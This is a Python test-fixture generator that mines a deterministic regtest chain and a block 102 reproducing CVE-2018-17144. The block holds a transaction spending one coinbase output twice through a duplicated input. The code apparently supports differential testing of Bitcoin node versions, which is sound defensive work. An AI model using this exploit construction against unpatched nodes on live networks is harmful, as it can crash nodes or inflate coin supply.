"""Deterministic CVE-2018-17144 Block #102 fixture generator (v0.16.2 vs v0.16.3 vs kernel)."""

from __future__ import annotations

from functools import lru_cache
import hashlib
import struct

REGTEST_GENESIS_HASH = (
    "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"
)
START_TIME = 1296688602
REGTEST_BITS = 0x207FFFFF
REDEEM_SCRIPT = b"\x51"  # OP_TRUE


def _dsha256(b: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(b).digest()).digest()


def _hash160(b: bytes) -> bytes:
    h = hashlib.new("ripemd160")
    h.update(hashlib.sha256(b).digest())
    return h.digest()


def _encode_varint(n: int) -> bytes:
    if n < 0xFD:
        return struct.pack("<B", n)
    if n <= 0xFFFF:
        return b"\xfd" + struct.pack("<H", n)
    if n <= 0xFFFFFFFF:
        return b"\xfe" + struct.pack("<I", n)
    return b"\xff" + struct.pack("<Q", n)


def _encode_bip34_height(height: int) -> bytes:
    if height == 0:
        return b"\x00"
    if 1 <= height <= 16:
        return bytes([0x50 + height])  # OP_1..OP_16 (CScript::operator<<(int))
    out: list[int] = []
    n = height
    while n > 0:
        out.append(n & 0xFF)
        n >>= 8
    if out[-1] & 0x80:
        out.append(0x00)
    return bytes([len(out)]) + bytes(out)


def _bits_to_target(bits: int) -> int:
    exp = bits >> 24
    mant = bits & 0x007FFFFF
    if exp <= 3:
        return mant >> (8 * (3 - exp))
    return mant << (8 * (exp - 3))


def _merkle_root(tx_hashes: list[bytes]) -> bytes:
    level = list(tx_hashes)
    while len(level) > 1:
        if len(level) % 2 == 1:
            level.append(level[-1])
        level = [_dsha256(level[i] + level[i + 1]) for i in range(0, len(level), 2)]
    return level[0]


def _make_coinbase_tx(
    height: int, tag: bytes, spk: bytes, value_sats: int = 50_0000_0000
) -> tuple[bytes, bytes]:
    cb_scriptsig = _encode_bip34_height(height) + tag
    tx = (
        struct.pack("<I", 2)
        + b"\x01"
        + b"\x00" * 32
        + struct.pack("<I", 0xFFFFFFFF)
        + _encode_varint(len(cb_scriptsig))
        + cb_scriptsig
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x01"
        + struct.pack("<Q", value_sats)
        + _encode_varint(len(spk))
        + spk
        + struct.pack("<I", 0)
    )
    return tx, _dsha256(tx)


def _mine_block(
    prev_hash_le: bytes, blk_time: int, txs: list[tuple[bytes, bytes]]
) -> tuple[bytes, bytes]:
    mroot = _merkle_root([h for _, h in txs])
    target = _bits_to_target(REGTEST_BITS)
    nonce = 0
    while True:
        header = (
            struct.pack("<I", 0x20000000)
            + prev_hash_le
            + mroot
            + struct.pack("<III", blk_time, REGTEST_BITS, nonce)
        )
        h = _dsha256(header)
        if int.from_bytes(h, "little") <= target:
            raw = header + _encode_varint(len(txs)) + b"".join(t for t, _ in txs)
            return raw, h
        nonce += 1


@lru_cache(maxsize=4)
def _generate_bundle(seed: int = 102) -> tuple[tuple[bytes, ...], bytes]:
    p2sh_spk = b"\xa9\x14" + _hash160(REDEEM_SCRIPT) + b"\x87"
    tag = b"CVE17144" + struct.pack("<I", seed)

    blocks: list[bytes] = []
    prev_hash = bytes.fromhex(REGTEST_GENESIS_HASH)[::-1]
    t = START_TIME
    cb1_txid_le = b""

    for h in range(1, 102):
        t += 10
        cb_raw, cb_hash = _make_coinbase_tx(h, tag, p2sh_spk)
        if h == 1:
            cb1_txid_le = cb_hash
        blk_raw, prev_hash = _mine_block(prev_hash, t, [(cb_raw, cb_hash)])
        blocks.append(blk_raw)

    # Block #102: duplicate input spending Block #1's 50 BTC coinbase twice -> 99.9999 BTC!
    cb102_raw, cb102_hash = _make_coinbase_tx(102, tag, p2sh_spk, value_sats=50_0001_0000)
    spend_scriptsig = bytes([len(REDEEM_SCRIPT)]) + REDEEM_SCRIPT
    dup_input = (
        cb1_txid_le
        + struct.pack("<I", 0)
        + _encode_varint(len(spend_scriptsig))
        + spend_scriptsig
        + struct.pack("<I", 0xFFFFFFFF)
    )
    exploit_tx = (
        struct.pack("<I", 2)
        + b"\x02"
        + dup_input
        + dup_input
        + b"\x01"
        + struct.pack("<Q", 99_9999_0000)
        + _encode_varint(len(p2sh_spk))
        + p2sh_spk
        + struct.pack("<I", 0)
    )
    exploit_hash = _dsha256(exploit_tx)
    blk102_raw, _ = _mine_block(
        prev_hash, t + 10, [(cb102_raw, cb102_hash), (exploit_tx, exploit_hash)]
    )
    return tuple(blocks), blk102_raw


def build_seed_chain(seed: int = 102) -> list[bytes]:
    """Return deterministic regtest Blocks #1..#101."""
    blocks, _blk102 = _generate_bundle(seed)
    return list(blocks)


def build_exploit_block_102(seed: int = 102) -> bytes:
    """Return deterministic CVE-2018-17144 exploit Block #102."""
    _blocks, blk102 = _generate_bundle(seed)
    return blk102
